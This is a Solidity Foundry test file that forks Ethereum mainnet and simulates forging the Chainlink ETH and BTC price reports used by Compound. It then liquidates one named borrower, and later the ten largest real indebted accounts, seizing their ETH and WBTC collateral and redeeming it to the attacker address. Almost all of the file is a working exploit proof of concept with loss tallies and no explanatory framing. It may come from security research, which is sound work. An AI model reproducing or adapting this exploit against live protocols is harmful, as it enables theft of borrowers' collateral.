// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function startPrank(address) external; function stopPrank() external; function store(address, bytes32, bytes32) external; function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface C { function liquidateBorrow(address, uint256, address) external returns (uint256); function borrowBalanceCurrent(address) external returns (uint256); function balanceOf(address) external view returns (uint256); function approve(address, uint256) external returns (bool); function redeem(uint256) external returns (uint256); function exchangeRateCurrent() external returns (uint256); }
interface P { function getUnderlyingPrice(address) external view returns (uint256); }
interface A { function latestRoundData() external view returns (uint80, int256, uint256, uint256, uint80); function minAnswer() external view returns (int192); function maxAnswer() external view returns (int192); function aggregator() external view returns (address); }
contract KT {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v);
    address constant ME = address(0xBEEF); C constant cETH = C(0x4Ddc2D193948926D02f9B1fE9e1daa0718270ED5); C constant cDAI = C(0x5d3a536E4D6DbD6114cc1Ead35777bAB948E3643); C constant DAI = C(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    P constant O = P(address(uint160(0x008cf42b08ad13761345531b839487aa4d113955d9))); A constant F = A(0x5f4eC3Df9cbd43714FE2740f5E3616155c5b8419); address constant V = address(uint160(0x0008cfd293d687b6cee139219a607acbbc10a6eb25));
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26700000); }
    function testLiquidate() public {
        A g = A(F.aggregator()); emit log_named_address("aggregator", address(g)); emit log_named_uint("min answer", uint256(uint192(g.minAnswer()))); emit log_named_uint("max answer", uint256(uint192(g.maxAnswer())));
        (uint80 r, int256 a, uint256 s, uint256 u, uint80 n) = F.latestRoundData(); emit log_named_uint("honest price, 8 decimals", uint256(a));
        vm.store(address(DAI), keccak256(abi.encode(ME, uint256(2))), bytes32(uint256(100000 ether))); vm.startPrank(ME); DAI.approve(address(cDAI), type(uint256).max);
        emit log_named_uint("victim debt DAI", cDAI.borrowBalanceCurrent(V)); uint256 vb = cETH.balanceOf(V); emit log_named_uint("victim cETH", vb);
        (bool ok, bytes memory d) = address(cDAI).call(abi.encodeCall(C.liquidateBorrow, (V, 100 ether, address(cETH)))); require(!ok || abi.decode(d, (uint256)) != 0, "healthy account was liquidated"); emit log_named_uint("at the honest price: call ok", ok ? 1 : 0); if (ok) emit log_named_uint("error code", abi.decode(d, (uint256)));
        vm.mockCall(address(g), abi.encodeCall(A.latestRoundData, ()), abi.encode(uint80(uint64(r)) + 1, int256(1e6), s, u, uint80(uint64(n)) + 1)); // the answer a forged report would set: 0.01 USD
        emit log_named_uint("oracle price after", O.getUnderlyingPrice(address(cETH)));
        uint256 rate = cETH.exchangeRateCurrent(); uint256 pD = O.getUnderlyingPrice(address(cDAI)); uint256 pE = O.getUnderlyingPrice(address(cETH));
        uint256 repay = vb * rate / 1e18 * pE / pD * 100 / 108 * 9999 / 10000; emit log_named_uint("DAI repaid", repay);
        require(cDAI.liquidateBorrow(V, repay, address(cETH)) == 0, "liquidation failed"); vm.clearMockedCalls(); emit log_named_uint("victim cETH after", cETH.balanceOf(V)); emit log_named_uint("attacker cETH", cETH.balanceOf(ME));
        require(cETH.redeem(cETH.balanceOf(ME)) == 0, "redeem failed"); emit log_named_uint("attacker ETH", ME.balance); vm.stopPrank();
    }
    struct W { address who; bool usdc; }
    function testTen() public { // the ten largest indebted accounts, both prices forged once
        W[10] memory w = [W(V, false), W(address(uint160(0x008a6917f38e825009721edd41038298fc584e2a74)), true), W(address(uint160(0x0073dc936eb57cc024f2a21c2ba3549e7328baa3f1)), false), W(address(uint160(0x00e6561ac05da200ea5cd9d05bec7e57d49fe3946f)), true), W(address(uint160(0x00ceef57f6c40a7cb2392eaad101ee0440aa43ba42)), false), W(address(uint160(0x002aea39e27fc87de4a63963687c6e188f062197b4)), false), W(address(uint160(0x006217c008da6ea46b6db500695287d77d03f79a42)), true), W(address(uint160(0x00a2e1e5e66ff1e1acc9c53f80b899c5c864972e29)), true), W(address(uint160(0x00037c5a4d00ddbe756bf3da4128d082df92725d61)), true), W(address(uint160(0x009b2856cfd31ffcc90088ee9c9b8082b838631599)), true)];
        C cW = C(address(uint160(0x00ccf4429db6322d5c611ee964527d42e5d685dd6a))); C cU = C(address(uint160(0x0039aa39c021dfbae8fac545936693ac917d5e7563))); C U = C(address(uint160(0x00a0b86991c6218b36c1d19d4a2e9eb0ce3606eb48)));
        vm.store(address(DAI), keccak256(abi.encode(ME, uint256(2))), bytes32(uint256(100000 ether))); vm.store(address(U), keccak256(abi.encode(ME, uint256(9))), bytes32(uint256(100000e6)));
        vm.startPrank(ME); DAI.approve(address(cDAI), type(uint256).max); U.approve(address(cU), type(uint256).max); uint256 pE0 = O.getUnderlyingPrice(address(cETH)); uint256 pW0 = O.getUnderlyingPrice(address(cW));
        address ae = F.aggregator(); address ab = A(address(uint160(0x00f4030086522a5beea4988f8ca5b36dbc97bee88c))).aggregator(); bytes memory z = abi.encode(uint80(9), int256(1e6), block.timestamp, block.timestamp, uint80(9));
        vm.mockCall(ae, abi.encodeCall(A.latestRoundData, ()), z); vm.mockCall(ab, abi.encodeCall(A.latestRoundData, ()), z);
        for (uint i; i < 10; i++) { C d = w[i].usdc ? cU : cDAI; for (uint j; j < 2; j++) { C c = j == 0 ? cETH : cW; uint256 b = c.balanceOf(w[i].who); uint256 v = b * c.exchangeRateCurrent() / 1e18 * O.getUnderlyingPrice(address(c)) / O.getUnderlyingPrice(address(d)) * 100 / 108 * 99 / 100; if (v < (w[i].usdc ? 100 : 1e14)) continue; require(d.liquidateBorrow(w[i].who, v, address(c)) == 0, "liquidation failed"); } }
        vm.clearMockedCalls(); emit log_named_uint("DAI spent", 100000 ether - DAI.balanceOf(ME)); emit log_named_uint("USDC spent", 100000e6 - U.balanceOf(ME)); uint256 qe = cETH.balanceOf(ME) * cETH.exchangeRateCurrent() / 1e18; uint256 qw = cW.balanceOf(ME) * cW.exchangeRateCurrent() / 1e18;
        emit log_named_uint("ETH seized", qe); emit log_named_uint("WBTC seized", qw); emit log_named_uint("USD at honest prices", (qe * pE0 + qw * pW0) / 1e36); require(cETH.redeem(cETH.balanceOf(ME)) == 0 && cW.redeem(cW.balanceOf(ME)) == 0, "redeem failed"); vm.stopPrank();
    }
}
